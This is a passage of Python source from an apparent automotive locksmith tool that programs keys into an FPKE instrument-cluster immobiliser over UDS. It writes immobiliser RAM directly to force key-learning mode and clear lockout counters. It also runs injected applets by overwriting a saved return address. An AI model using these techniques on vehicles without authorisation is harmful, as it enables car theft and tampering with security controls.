    cur_key = getattr(link, "sw_profile", None)
    active_prof = _resolve_link_profile(link)
    active_bases = (
        int(active_prof["ram_eel67_addr"]),
        int(active_prof["ram_eel68_addr"]),
        int(active_prof["ram_eel69_addr"]),
    )
    cand_bases: list[tuple[int, int, int]] = []
    for p_name in ([cur_key] if cur_key in FPKE_PROFILES else []) + list(FPKE_PROFILES):
        p_dict = FPKE_PROFILES[str(p_name)]
        b_tup = (int(p_dict["ram_eel67_addr"]), int(p_dict["ram_eel68_addr"]), int(p_dict["ram_eel69_addr"]))
        if b_tup not in cand_bases:
            cand_bases.append(b_tup)

    kc_clean = "".join(kc_hex.split())
    if len(kc_clean) == 32:
        kc_bytes = bytes.fromhex(kc_clean)
        for b67, b68, b69 in cand_bases:
            with contextlib.suppress(Exception):
                if fpke_read_memory_0x23(link, b68 + 0x26, 16) == kc_bytes:
                    return b67, b68, b69
    if cur_key in FPKE_PROFILES and cur_key != "83a":
        return active_bases
    for b67, b68, b69 in cand_bases:
        with contextlib.suppress(Exception):
            mode_val = fpke_read_memory_0x23(link, b68 + 0x49, 1)[0]
            if mode_val <= 5:
                return b67, b68, b69
    return active_bases


def fpke_prepare_additive_coil_learning(
    link: FpkeCanLink,
    *,
    s0_hex: str,
    s1_hex: str,
    kc_hex: str = "",
    allowed_keys: int = 3,
    existing_key_display_ids: list[str] | None = None,
    expected_crc_a_le: bytes | str | None = None,
    expected_crc_b_le: bytes | str | None = None,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    wake_seconds: float = 4.0,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Method A (non-destructive): enter LF coil key-addition mode (`mode = 5`) via `UDS 0x3D` RAM setup without `2E 02F7`.

    Writes `S0 || S1` into the `EEL 0x69` RAM mirror (`0xFEDF1E2C` on SW 83A / `0xFEDF4A58` on SW 1703), sets bit 0
    of `immo_flags` (`0x52FA.0 = 1`), keeps all existing learned key IDs in `EEL 0x67` (`0xFEDF29E8` / `0xFEDF5306`),
    raises `allowed_keys` (e.g. `learned + 1`), clears `key_over_can` bit 7 (`0x5303.7 = 0` for local LF coil while
    remembering any KESSY flag for `80 00` restoration), and switches `immo_mode = 5` (`0x5301 = 5`) so internal
    transition `k = 7` stays in `mode = 5` even if `learned < allowed`.
    """
    from contitool.core.fpke import fpke_verify_s0_s1

    s0 = bytes.fromhex("".join(s0_hex.split()))
    s1 = bytes.fromhex("".join(s1_hex.split()))
    ver = fpke_verify_s0_s1(s0, s1, expected_crc_a_le, expected_crc_b_le)
    if not ver["valid"]:
        raise RuntimeError(
            tr(
                f"Проверка S0/S1 не пройдена: CRC-32(A)={ver['crc_a_le_hex']} (ожидался {ver['expected_crc_a_le_hex']}), "
                f"CRC-32(B)={ver['crc_b_le_hex']} (ожидался {ver['expected_crc_b_le_hex']}). Подготовка режима дообучения заблокирована.",
                f"S0/S1 verification failed: CRC-32(A)={ver['crc_a_le_hex']} (expected {ver['expected_crc_a_le_hex']}), "
                f"CRC-32(B)={ver['crc_b_le_hex']} (expected {ver['expected_crc_b_le_hex']}). Refusing to enter additive mode.",
            )
        )

    link.start_keepalive()
    fpke_ensure_level8(link, frame_delay=frame_delay, wake_seconds=wake_seconds, reporter=reporter)

    # Read current live state via 02ED/02E5.. first
    pre_poll = fpke_coil_poll_transponder(link, reporter=reporter)
    cur_learned = int(pre_poll.get("learned_keys") or 0)
    live_ids = list(pre_poll.get("learned_key_ids") or [])
    if not live_ids and existing_key_display_ids:
        live_ids = [k.strip().upper() for k in existing_key_display_ids if k and k.strip().upper() != "FFFFFFFF"]
        if cur_learned == 0:
            cur_learned = len(live_ids)

    target_allowed = max(cur_learned + 1, min(8, int(allowed_keys)))
    if target_allowed > 8:
        raise RuntimeError(tr("Все 8 слотов ключей уже заняты.", "All 8 key slots are already full."))

    link.request_uds(b"\x10\x60", 0x50, timeout=2.0)

    r67_base, r68_base, r69_base = _detect_fpke_nvm_ram_bases(link, kc_hex)

    # Read current EEL 0x67 RAM mirror (37 bytes) and preserve existing learned key IDs
    r67_raw = bytearray(fpke_read_memory_0x23(link, r67_base, 37))
    if len(r67_raw) != 37 or r67_raw == bytearray(b"\xaa" * 37):
        r67_raw = bytearray(b"\xff" * 32 + bytes([target_allowed, cur_learned & 0x0F, 0, 0, 0]))
        for idx, disp_id in enumerate(live_ids[:cur_learned]):
            if len(disp_id) == 8:
                r67_raw[idx * 4 : (idx + 1) * 4] = bytes.fromhex(disp_id)[::-1]
    else:
        ram_learned = r67_raw[0x21] & 0x0F
        if 0 < ram_learned <= 8:
            cur_learned = ram_learned
            target_allowed = max(cur_learned + 1, min(8, int(allowed_keys)))
            if target_allowed > 8:
                raise RuntimeError(tr("Все 8 слотов ключей уже заняты.", "All 8 key slots are already full."))
        # Ensure free slots [cur_learned..7] are 0xFFFFFFFF so 0x13DFA6 treats new blank key as unlearned
        for slot in range(cur_learned, 8):
            r67_raw[slot * 4 : (slot + 1) * 4] = b"\xff\xff\xff\xff"
        r67_raw[0x20] = target_allowed
        r67_raw[0x21] = (r67_raw[0x21] & 0xF0) | (cur_learned & 0x0F)

    # Read current EEL 0x68 flags/mode/key_over_can bytes at +0x42..+0x4B (10 bytes)
    r68_tail = bytearray(fpke_read_memory_0x23(link, r68_base + 0x42, 10))
    kessy_saved = False
    if len(r68_tail) != 10 or r68_tail == bytearray(b"\xaa" * 10):
        r68_tail = bytearray([0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x05, 0x01, 0x00])
        link._saved_coil_key_flags = None
    else:
        if r68_tail[0] == 0xFF:
            r68_tail[0] = 0x01
        else:
            r68_tail[0] |= 0x01  # 0x52FA bit 0 := 1 (S0/S1 present in 0x69)
        r68_tail[1:7] = b"\x00" * 6  # clear any lockout counters in RAM
        r68_tail[7] = 0x05           # 0x5301 := 5 (additive key learning mode 5; stays in 5 when learned < allowed)
        orig_5303 = r68_tail[9]
        if orig_5303 == 0xFF:
            r68_tail[9] = 0x00
            link._saved_coil_key_flags = None
        else:
            if orig_5303 & 0x80:
                link._saved_coil_key_flags = (r68_base + 0x4B, orig_5303)
                kessy_saved = True
            else:
                link._saved_coil_key_flags = None
            r68_tail[9] = orig_5303 & ~0x80  # 0x5303 bit 7 := 0 (local LF coil active during learning)

    # Write S0||S1 to EEL 0x69 RAM, updated EEL 0x67 RAM, and EEL 0x68 tail to RAM via 0x3D
    fpke_write_memory_0x3d(link, r69_base, s0 + s1)
    fpke_write_memory_0x3d(link, r67_base, bytes(r67_raw))
    fpke_write_memory_0x3d(link, r68_base + 0x42, bytes(r68_tail))

    poll = fpke_coil_poll_transponder(link, reporter=reporter)
    free_slots = max(0, target_allowed - cur_learned)
    msg = tr(
        f"Режим дообучения (режим 5, Способ А) активирован в ОЗУ без удаления старых ключей: "
        f"сохранено {cur_learned} кл., открыто для добавления: {free_slots} (разрешено: {target_allowed}). "
        "Приложите только новую болванку к катушке и нажмите «2. Обучить ключ в катушке (40 00)».",
        f"Additive learning mode (mode 5, Method A) activated in RAM without erasing old keys: "
        f"preserved {cur_learned} key(s), open for addition: {free_slots} (allowed: {target_allowed}). "
        "Place only the new blank key on the coil and click “2. Learn key in coil (40 00)”.",
    )
    reporter.success(msg)
    return {
        "ok": True,
        "method": "additive_ram_mode5",
        "immo_mode": 5,
        "kessy_preserved": kessy_saved,
        "summary": msg,
        "preserved_keys": cur_learned,
        "allowed_keys": target_allowed,
        "r67_ram_addr": f"0x{r67_base:08X}",
        "r68_ram_addr": f"0x{r68_base:08X}",
        "r69_ram_addr": f"0x{r69_base:08X}",
        "poll": poll,
    }


def fpke_start_coil_key_learning(
    link: FpkeCanLink,
    *,
    vin: str,
    s0_hex: str,
    s1_hex: str,
    kc_hex: str,
    power_class: int,
    allowed_keys: int,
    partner_mask: int = 0x01,
    key_flags: int = 0x00,
    status_5302: int = 0x00,
    expected_crc_a_le: bytes | str | None = None,
    expected_crc_b_le: bytes | str | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Step 1 of LF coil key learning: validate `S0/S1` CRC-32 and send `2E 02F7` to enter `mode 2` (`allowed_keys = N, learned = 0`)."""
    from contitool.core.fpke import build_fpke_02f7_payload, fpke_verify_s0_s1

    s0 = bytes.fromhex("".join(s0_hex.split()))
    s1 = bytes.fromhex("".join(s1_hex.split()))
    kc = bytes.fromhex("".join(kc_hex.split()))
    ver = fpke_verify_s0_s1(s0, s1, expected_crc_a_le, expected_crc_b_le)
    if not ver["valid"]:
        raise RuntimeError(
            tr(
                f"Проверка S0/S1 не пройдена: CRC-32(A)={ver['crc_a_le_hex']} (ожидался {ver['expected_crc_a_le_hex']}), "
                f"CRC-32(B)={ver['crc_b_le_hex']} (ожидался {ver['expected_crc_b_le_hex']}). Отправка 02F7 заблокирована.",
                f"S0/S1 verification failed: CRC-32(A)={ver['crc_a_le_hex']} (expected {ver['expected_crc_a_le_hex']}), "
                f"CRC-32(B)={ver['crc_b_le_hex']} (expected {ver['expected_crc_b_le_hex']}). Refusing to send 02F7.",
            )
        )

    link.start_keepalive()
    link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
    st_02ef = link.request_uds(b"\x22\x02\xef", 0x62, timeout=2.0)[3:]
    if st_02ef and st_02ef[0] > 0:
        raise RuntimeError(
            tr(
                f"Класс 0 (02E3/02F7) заблокирован таймером защиты: осталось {st_02ef[0]} мин.",
                f"Class 0 (02E3/02F7) lockout timer is active: {st_02ef[0]} min remaining.",
            )
        )

    if key_flags & 0x80:
        link._saved_coil_key_flags = (None, key_flags & 0xFF)
    else:
        link._saved_coil_key_flags = None
    req_02f7, _plain = build_fpke_02f7_payload(
        vin=vin,
        s0=s0,
        s1=s1,
        current_kc=kc,
        power_class=power_class,
        allowed_keys=allowed_keys,
        partner_mask=partner_mask,
        key_flags=key_flags,
        status_5302=status_5302,
        force_local_coil=True,
    )
    reporter.info(
        tr(
            f"Отправка пакета адаптации 2E 02F7 (87 Б, разрешено ключей: {allowed_keys}, катушка LF)…",
            f"Sending adaptation block 2E 02F7 (87 B, allowed keys: {allowed_keys}, LF coil)…",
        )
    )
    link.request_uds(req_02f7, 0x6E, timeout=8.0)
    poll = fpke_coil_poll_transponder(link, reporter=reporter)
    msg = tr(
        f"Режим обучения открыт (2E 02F7 принят): разрешено ключей {allowed_keys}, обучено {poll['learned_keys']}. "
        "По очереди прикладывайте ключи к катушке и нажимайте «Обучить ключ в катушке».",
        f"Learning session opened (2E 02F7 accepted): allowed {allowed_keys}, learned {poll['learned_keys']}. "
        "Place each key on the coil one by one and click “Learn key in coil”.",
    )
    reporter.success(msg)
    return {
        "ok": True,
        "summary": msg,
        "allowed_keys": allowed_keys,
        "poll": poll,
    }


def fpke_learn_next_key_on_coil(
    link: FpkeCanLink,
    *,
    param: int = 0x00,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Step 2 of LF coil key learning: send `2E 02E1 00 00 40 <param>` to program/register the transponder currently in the LF coil."""
    from contitool.core.fpke import build_fpke_02e1_request

    link.start_keepalive()
    link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
    req = build_fpke_02e1_request(0x40, param & 0xFF)
    reporter.info(
        tr(
            "Запуск обучения ключа на штатной катушке (2E 02E1 00 00 40 00) — держите ключ у катушки (~3–5 с)…",
            "Starting key learning on stock LF coil (2E 02E1 00 00 40 00) — hold key at the coil (~3–5 s)…",
        )
    )
    try:
        link.request_uds(req, 0x6E, timeout=12.0)
    except UdsNegativeResponse as exc:
        if exc.sid == 0x2E and exc.nrc == 0x25:
            diag_poll: dict[str, Any] | None = None
            with contextlib.suppress(Exception):
                diag_poll = fpke_coil_poll_transponder(link, reporter=reporter)
            coil_id = diag_poll.get("coil_key_id") if diag_poll else None
            tp_locked = bool(diag_poll.get("transponder_locked")) if diag_poll else False
            tp_known = bool(diag_poll.get("transponder_known")) if diag_poll else False
            if coil_id and tp_locked and not tp_known:
                raise RuntimeError(
                    tr(
                        f"Обучение ключа в катушке отклонено (NRC 0x25 / 7f2e25): чип в катушке ({coil_id}) "
                        "ЗАЛОЧЕН под другой автомобиль (б/у транспондер Megamos AES). Штатная катушка не может "
                        "перезаписать залоченный чип — приложите чистую незалоченную болванку MQB48 / Megamos AES "
                        "(или Xhorse XT27A / XSMQB1EN).",
                        f"Key learning in LF coil rejected (NRC 0x25 / 7f2e25): transponder {coil_id} in the coil "
                        "is LOCKED to another vehicle (used Megamos AES chip). The stock LF coil cannot overwrite "
                        "a locked transponder — use a blank unlocked MQB48 / Megamos AES chip (or Xhorse XT27A / XSMQB1EN).",
                    )
                ) from exc
            if coil_id and tp_known:
                raise RuntimeError(
                    tr(
                        f"Обучение ключа в катушке отклонено (NRC 0x25 / 7f2e25): в катушке находится уже обученный "
                        f"ключ этого автомобиля ({coil_id}). Уберите рабочий ключ и приложите чистую болванку "
                        "MQB48 / Megamos AES.",
                        f"Key learning in LF coil rejected (NRC 0x25 / 7f2e25): transponder {coil_id} is already "
                        "a learned key of this vehicle. Remove the working key and hold a blank MQB48 / Megamos AES key at the coil.",
                    )
                ) from exc
            if not coil_id:
                raise RuntimeError(
                    tr(
                        "Обучение ключа в катушке отклонено (NRC 0x25 / 7f2e25): штатная катушка 125 кГц не видит "
                        "транспондер Megamos AES (MQB48). Проверьте: (1) это действительно ключ/чип MQB48 "
                        "(Megamos AES / ID48-AES, а не MQB49/5C вроде 6F0..., обычный ID48 или пустой корпус), "
                        "(2) ключ плотно приложен к катушке и рядом нет второго ключа.",
                        "Key learning in LF coil rejected (NRC 0x25 / 7f2e25): the stock 125 kHz coil did not detect "
                        "any Megamos AES (MQB48) transponder. Verify that (1) the key/chip is MQB48 (Megamos AES / ID48-AES, "
                        "not MQB49/5C such as 6F0..., legacy ID48, or an empty shell) and (2) the key is held squarely "
                        "against the coil with no second key nearby.",
                    )
                ) from exc
            raise RuntimeError(
                tr(
                    f"Обучение ключа в катушке отклонено (NRC 0x25 / 7f2e25): чип {coil_id} обнаружен, "
                    "но запись/фиксация транспондера не завершилась за таймаут. Проверьте совместимость болванки "
                    "(MQB48 Megamos AES), положение ключа у катушки и секрет S0/S1.",
                    f"Key learning in LF coil rejected (NRC 0x25 / 7f2e25): transponder {coil_id} was detected, "
                    "but programming/locking did not complete in time. Check blank compatibility (MQB48 Megamos AES), "
                    "coil alignment, and S0/S1.",
                )
            ) from exc
        raise
    poll = fpke_coil_poll_transponder(link, reporter=reporter)
    learned = poll["learned_keys"]
    rem = poll["remaining_keys"]
    ids_str = ", ".join(poll["learned_key_ids"]) if poll["learned_key_ids"] else (poll["coil_key_id"] or "—")
    msg = tr(
        f"Ключ успешно обучен через катушку! Обучено: {learned} (осталось: {rem}) • ID: {ids_str}",
        f"Key learned via LF coil! Learned: {learned} (remaining: {rem}) • ID: {ids_str}",
    )
    reporter.success(msg)
    return {
        "ok": True,
        "summary": msg,
        "learned_keys": learned,
        "remaining_keys": rem,
        "learned_key_ids": poll["learned_key_ids"],
        "coil_key_id": poll["coil_key_id"],
        "poll": poll,
    }


def fpke_finish_coil_key_learning(
    link: FpkeCanLink,
    *,
    sync_channel3: bool = False,
    restore_key_flags: int | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Step 3 of LF coil key learning: send `2E 02E1 00 00 80 00` (or `80 01`) to exit learning mode (`mode -> 1`) and erase `S0/S1`."""
    from contitool.core.fpke import build_fpke_02e1_request

    link.start_keepalive()

    # Restore KESSY key_over_can flag (0x5303 bit 7) in RAM before 80 00 flushes EEL 0x68 to DataFlash
    saved_pair = link._saved_coil_key_flags
    eff_restore_flags = restore_key_flags if restore_key_flags is not None else (saved_pair[1] if saved_pair else None)
    needs_kessy_restore = eff_restore_flags is not None and bool(eff_restore_flags & 0x80)
    kessy_restored = False
    if needs_kessy_restore and eff_restore_flags is not None:
        has_l8 = link.level8_active or fpke_check_level8(link) is not None
        if not has_l8 and not link.via_gateway:
            with contextlib.suppress(Exception):
                fpke_ensure_level8(link, wake_seconds=1.5, reporter=reporter)
                has_l8 = bool(link.level8_active or fpke_check_level8(link) is not None)
        if has_l8:
            with contextlib.suppress(Exception):
                link.request_uds(b"\x10\x60", 0x50, timeout=2.0)
                flag_addr = (
                    saved_pair[0]
                    if (saved_pair is not None and saved_pair[0] is not None)
                    else (_detect_fpke_nvm_ram_bases(link)[1] + 0x4B)
                )
                cur_b = fpke_read_memory_0x23(link, flag_addr, 1)[0]
                base_b = 0x00 if cur_b in (0xAA, 0xFF) else (cur_b & 0x3F)
                fpke_write_memory_0x3d(link, flag_addr, bytes([base_b | (eff_restore_flags & 0xC0)]))
                kessy_restored = True

    link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
    param = 0x01 if sync_channel3 else 0x00
    req = build_fpke_02e1_request(0x80, param)
    used_fallback_80_00 = False
    promoted_mode2 = False

    def _promote_mode2_if_needed(exc: Exception) -> bool:
        nonlocal promoted_mode2
        if promoted_mode2 or not isinstance(exc, UdsNegativeResponse) or exc.nrc not in (0x7F, 0x22):
            return False
        if not (link.level8_active or fpke_check_level8(link) is not None):
            return False
        with contextlib.suppress(Exception):
            link.request_uds(b"\x10\x60", 0x50, timeout=2.0)
            _, r68_base, _ = _detect_fpke_nvm_ram_bases(link)
            cur_mode = fpke_read_memory_0x23(link, r68_base + 0x49, 1)[0]
            if cur_mode in (2, 3):
                fpke_write_memory_0x3d(link, r68_base + 0x49, b"\x05")
                link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
                promoted_mode2 = True
                return True
            link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
        return False

    try:
        link.request_uds(req, 0x6E, timeout=20.0 if sync_channel3 else 8.0)
    except Exception as exc:
        if _promote_mode2_if_needed(exc):
            try:
                link.request_uds(req, 0x6E, timeout=20.0 if sync_channel3 else 8.0)
            except Exception:
                if not sync_channel3:
                    raise
                link.request_uds(build_fpke_02e1_request(0x80, 0x00), 0x6E, timeout=8.0)
                used_fallback_80_00 = True
        else:
            if not sync_channel3:
                raise
            reporter.info(
                tr(
                    "Узел 0x0E (BCM 09) не ответил по каналу 3 (работа на стенде) — завершение обучения командой 80 00…",
                    "Node 0x0E (BCM 09) did not answer on channel 3 (bench mode) — finishing with 80 00…",
                )
            )
            link.request_uds(build_fpke_02e1_request(0x80, 0x00), 0x6E, timeout=8.0)
            used_fallback_80_00 = True

    if not needs_kessy_restore or kessy_restored:
        link._saved_coil_key_flags = None

    key_crc_hex: str | None = None
    with contextlib.suppress(Exception):
        r_02fa = link.request_uds(b"\x22\x02\xfa", 0x62, timeout=2.0)
        if len(r_02fa) >= 8:
            key_crc_hex = r_02fa[4:8].hex().upper()

    poll = fpke_coil_poll_transponder(link, reporter=reporter)
    msg = tr(
        f"Обучение ключей завершено (режим 1, S0/S1 стёрты). Активных ключей: {poll['learned_keys']}.",
        f"Key learning completed (mode 1, S0/S1 erased). Active keys: {poll['learned_keys']}.",
    )
    reporter.success(msg)
    return {
        "ok": True,
        "summary": msg,
        "learned_keys": poll["learned_keys"],
        "remaining_keys": poll["remaining_keys"],
        "learned_key_ids": poll["learned_key_ids"],
        "key_list_crc32": key_crc_hex,
        "used_fallback_80_00": used_fallback_80_00,
        "promoted_mode2": promoted_mode2,
        "kessy_restored": kessy_restored,
        "poll": poll,
    }


# ────────────────────────────── DataFlash FACI Blank-Check & Writer ──────────────────────────────


def fpke_read_dflash_blank_checked(
    link: FpkeCanLink,
    *,
    offset: int = 0,
    length: int = FPKE_DFLASH_SIZE,
    cpu_dflash: bytes | None = None,
    attempts: int = 8,
    retry_delay: float = 0.15,
    reporter: OperationReporter = NULL_REPORTER,
) -> tuple[bytes, bytearray]:
    """Blank-check `[offset, offset + length)` of RV40F DataFlash via FACI `0x71` and return `(clean_slice, word_mask)`."""
    if offset < 0 or length <= 0 or offset + length > FPKE_DFLASH_SIZE or offset % 128 != 0 or length % 128 != 0:
        raise ValueError(f"Invalid DataFlash blank-check range: offset=0x{offset:X}, length=0x{length:X}")

    if cpu_dflash is not None and len(cpu_dflash) >= offset + length:
        raw_slice = bytes(cpu_dflash[offset : offset + length])
    else:
        raw_slice, _ = fpke_read_region_in_session(
            link,
            mode="direct",
            source=FPKE_DFLASH_ADDR + offset,
            length=length,
            use_stream=False,
            label="DataFlash (CPU)",
            reporter=reporter,
        )

    clean_buf = bytearray(raw_slice)
    word_mask = bytearray(length)
    prof = _refine_link_profile_from_stack(link)
    bc_payload = build_fpke_dflash_bc_applet(
        applet_entry=int(prof["applet_entry"]),
        caller_return=int(prof["caller_return"]),
        caller_r29=int(prof["caller_r29"]),
    )

    with _applet_ram_guard(
        link,
        bc_payload,
        param_size=8,
        save_result=True,
        payload_factory=lambda p: build_fpke_dflash_bc_applet(
            applet_entry=int(p["applet_entry"]),
            caller_return=int(p["caller_return"]),
            caller_r29=int(p["caller_r29"]),
        ),
    ) as guard_state:
        prof = _resolve_link_profile(link)
        app_entry = int(prof["applet_entry"])
        src_param = int(prof["source_param"])
        res_addr = int(prof["result_addr"])
        saved_ret_addr = int(prof["saved_return"])
        rel = 0
        while rel < length:
            reporter.check_cancelled()
            step_bytes = min(512, length - rel)
            groups = step_bytes // 128
            cur_off = offset + rel
            raw_res = b""
            for attempt in range(1, max(1, attempts) + 1):
                fpke_write_memory_0x3d(link, src_param, struct.pack("<II", cur_off, groups))
                fpke_write_memory_0x3d(link, saved_ret_addr, app_entry.to_bytes(4, "little"))
                raw_res = fpke_read_memory_0x23(link, res_addr, FPKE_RESULT_SIZE)
                mark = raw_res[256:260]
                if mark == b"SCAN":
                    break
                if mark == b"BUSY" and attempt < attempts:
                    time.sleep(retry_delay)
                    continue
                raise RuntimeError(f"DataFlash blank-check applet marker mismatch at 0x{cur_off:04X}: {mark.hex()}")

            for grp in range(groups):
                bits = struct.unpack_from("<I", raw_res, grp * 4)[0]
                base_rel = rel + grp * 128
                for w_idx in range(32):
                    w_pos = base_rel + w_idx * 4
                    if (bits >> w_idx) & 1 and not (
                        offset + w_pos >= FPKE_DFLASH_ICUS_OFFSET
                        and raw_slice[w_pos : w_pos + 4] == b"\xff\xff\xff\xff"
                    ):
                        word_mask[w_pos : w_pos + 4] = b"\xff\xff\xff\xff"
                    else:
                        clean_buf[w_pos : w_pos + 4] = b"\xff\xff\xff\xff"
            rel += step_bytes
            reporter.progress(rel, length, unit="B", detail=f"BlankCheck @ 0x{offset + rel:04X}")

    if not guard_state.get("ram_restored"):
        raise RuntimeError("Failed to restore applet RAM after DataFlash blank-check")
    return bytes(clean_buf), word_mask


def _build_faci_block_jobs(
    live_clean_df: bytes,
    live_mask: bytes | bytearray,
    target_clean_df: bytes,
    target_mask: bytes | bytearray,
    *,
    vb_size: int = 0x800,
    pool_end: int = 28 * 0x800,
    only_offsets: set[int] | None = None,
) -> list[dict[str, Any]]:
    """Build power-fail-safe 64-byte FACI block jobs transforming `(live_clean_df, live_mask)` -> `(target_clean_df, target_mask)`."""
    raw_jobs: list[dict[str, Any]] = []
    for blk_off in range(0, FPKE_DFLASH_SIZE, 64):
        if only_offsets is not None and blk_off not in only_offsets:
            continue
        live_m16 = 0
        tgt_m16 = 0
        same_programmed = True
        subset_match = True
        for w in range(16):
            pos = blk_off + w * 4
            l_prog = any(live_mask[pos : pos + 4])
            t_prog = any(target_mask[pos : pos + 4])
            l_word = live_clean_df[pos : pos + 4]
            t_word = target_clean_df[pos : pos + 4]
            if l_prog:
                live_m16 |= 1 << w
            if t_prog:
                tgt_m16 |= 1 << w
            if l_prog != t_prog or (t_prog and l_word != t_word):
                same_programmed = False
            if l_prog and (not t_prog or l_word != t_word):
                subset_match = False

        if same_programmed:
            continue
        if (
            blk_off >= FPKE_DFLASH_ICUS_OFFSET
            and live_clean_df[blk_off : blk_off + 64] == b"\xff" * 64
            and target_clean_df[blk_off : blk_off + 64] == b"\xff" * 64
        ):
            # Top 2 KiB (0xF800..0xFFFF, above the 992-block FDL host ceiling) is reserved for ICU-S2 SHE on ICUSD
            # units: CPU reads return 0xFF while FACI 0x71 sets BCST/protection bits, so never schedule erase/program.
            continue
        if subset_match:
            do_erase = False
            prog_mask = tgt_m16 & ~live_m16
        else:
            do_erase = True
            prog_mask = tgt_m16
        raw_jobs.append(
            {
                "blk_off": blk_off,
                "do_erase": do_erase,
                "prog_mask": prog_mask,
                "target_mask16": tgt_m16,
                "data": bytes(target_clean_df[blk_off : blk_off + 64]),
            }
        )

    # Compute the actual DRP/data separator per VB from target EEL DRPs (each DRP is 16 B from +0x18)
    drp_sep_by_vb: dict[int, int] = {}
    for v_idx in range(pool_end // vb_size):
        vb_off = v_idx * vb_size
        pos = 0x18
        while pos + 0x10 <= vb_size - 4:
            if not any(target_mask[vb_off + pos : vb_off + pos + 4]):
                break
            if struct.unpack_from("<I", target_clean_df, vb_off + pos)[0] != EEL_MARK:
                break
            if not (
                (
                    any(target_mask[vb_off + pos + 8 : vb_off + pos + 12])
                    and struct.unpack_from("<I", target_clean_df, vb_off + pos + 8)[0] == EEL_MARK
                )
                or (
                    any(target_mask[vb_off + pos + 4 : vb_off + pos + 8])
                    and struct.unpack_from("<I", target_clean_df, vb_off + pos + 4)[0] == EEL_MARK
                )
            ):
                break
            pos += 0x10
        drp_sep_by_vb[v_idx] = max(0x40, (pos + 63) & ~63)

    # On recycled VBs where both block 0x000 (A0/I0) and block (vb_size - 64) (I1) are erased,
    # erase block 0x000 first (clearing A0 before I1) so a mid-write power loss never revives stale data.
    jobs_by_off = {int(j["blk_off"]): j for j in raw_jobs}
    tagged_jobs: list[tuple[tuple[int, int, int], dict[str, Any]]] = []
    recycled_vbs: set[int] = set()
    for v_idx in range(pool_end // vb_size):
        hdr_off = v_idx * vb_size
        tail_off = hdr_off + vb_size - 64
        j_hdr = jobs_by_off.get(hdr_off)
        j_tail = jobs_by_off.get(tail_off)
        if j_hdr is not None and j_tail is not None and j_hdr["do_erase"] and j_tail["do_erase"]:
            recycled_vbs.add(v_idx)

    for job in raw_jobs:
        off = int(job["blk_off"])
        if off >= pool_end:
            tagged_jobs.append(((1000, 0, off), job))
            continue
        vb_idx = off // vb_size
        in_vb = off % vb_size
        sep = drp_sep_by_vb.get(vb_idx, 0x180)
        if vb_idx in recycled_vbs and in_vb == 0:
            if int(job["prog_mask"]) == 0:
                tagged_jobs.append(((vb_idx, 0, 0), job))
            else:
                tagged_jobs.append(
                    (
                        (vb_idx, 0, 0),
                        {
                            "blk_off": off,
                            "do_erase": True,
                            "prog_mask": 0,
                            "target_mask16": 0,
                            "data": b"\xff" * 64,
                        },
                    )
                )
                tagged_jobs.append(
                    (
                        (vb_idx, 2, 0),
                        {
                            "blk_off": off,
                            "do_erase": False,
                            "prog_mask": int(job["prog_mask"]),
                            "target_mask16": int(job["target_mask16"]),
                            "data": bytes(job["data"]),
                        },
                    )
                )
            continue
        # Phase 1: record data blocks (high-to-low); Phase 2: DRP/header blocks (low-to-high)
        if in_vb < sep:
            tagged_jobs.append(((vb_idx, 2, in_vb), job))
        else:
            tagged_jobs.append(((vb_idx, 1, -in_vb), job))

    tagged_jobs.sort(key=lambda item: item[0])
    return [job for _, job in tagged_jobs]


def _refuse_slow_adapter_write(interface: str, blocks: int) -> None:
    """Refuse a DataFlash write of more than `FPKE_SLOW_ADAPTER_MAX_BLOCKS` blocks over a non-native adapter.

    Called before anything is written. A VAS 6154 sends one frame per 3-7 ms: a rewrite this large runs for minutes,
    and a VCI that drops mid-list leaves the cluster with part of the diff."""
    if interface in FPKE_NATIVE_INTERFACES or blocks <= FPKE_SLOW_ADAPTER_MAX_BLOCKS:
        return
    name_ru = "VAS 6154 / VNCI" if interface == "dpdu" else f"адаптер «{interface}»"
    name_en = "a VAS 6154 / VNCI" if interface == "dpdu" else f"adapter “{interface}”"
    raise RuntimeError(tr(
        f"Запись {blocks} блоков DataFlash через {name_ru} не начата: через этот адаптер разрешено не больше "
        f"{FPKE_SLOW_ADAPTER_MAX_BLOCKS} блоков за раз. Для большой перезаписи подключите CANable / candleLight "
        f"(через шлюз или напрямую к T18).",
        f"Writing {blocks} DataFlash blocks through {name_en} was not started: this adapter is limited to "
        f"{FPKE_SLOW_ADAPTER_MAX_BLOCKS} blocks per write. For a large rewrite connect a CANable / candleLight "
        f"(through the gateway or directly to T18).",
    ))


def fpke_write_dflash_blocks_in_session(
    link: FpkeCanLink,
    block_jobs: list[dict[str, Any]],
    *,
    attempts: int = 8,
    retry_delay: float = 0.15,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Execute 64-byte RV40F DataFlash block erase/program jobs in an open level-8 + IDAUTH-unlocked session."""
    if not block_jobs:
        return {
            "blocks_written": 0,
            "blocks_erased": 0,
            "words_programmed": 0,
            "busy_retries": 0,
            "ram_restored": True,
        }

    prof = _refine_link_profile_from_stack(link)
    wr_payload = build_fpke_dflash_write_applet(
        applet_entry=int(prof["applet_entry"]),
        caller_return=int(prof["caller_return"]),
    )
    erased_cnt = 0
    words_cnt = 0
    busy_retries = 0
    skipped_icus_offsets: list[int] = []
    warned_icus = False
    reporter.reset_stage_timer()
    reporter.progress(0, len(block_jobs), unit="blk", detail="FACI DataFlash Write")

    with _applet_ram_guard(
        link,
        wr_payload,
        param_size=72,
        save_result=True,
        payload_factory=lambda p: build_fpke_dflash_write_applet(
            applet_entry=int(p["applet_entry"]),
            caller_return=int(p["caller_return"]),
        ),
    ) as guard_state:
        wr_payload = bytes(guard_state.get("payload", wr_payload))
        prof = _resolve_link_profile(link)
        app_entry = int(prof["applet_entry"])
        src_param = int(prof["source_param"])
        res_addr = int(prof["result_addr"])
        saved_ret_addr = int(prof["saved_return"])
        for idx, job in enumerate(block_jobs):
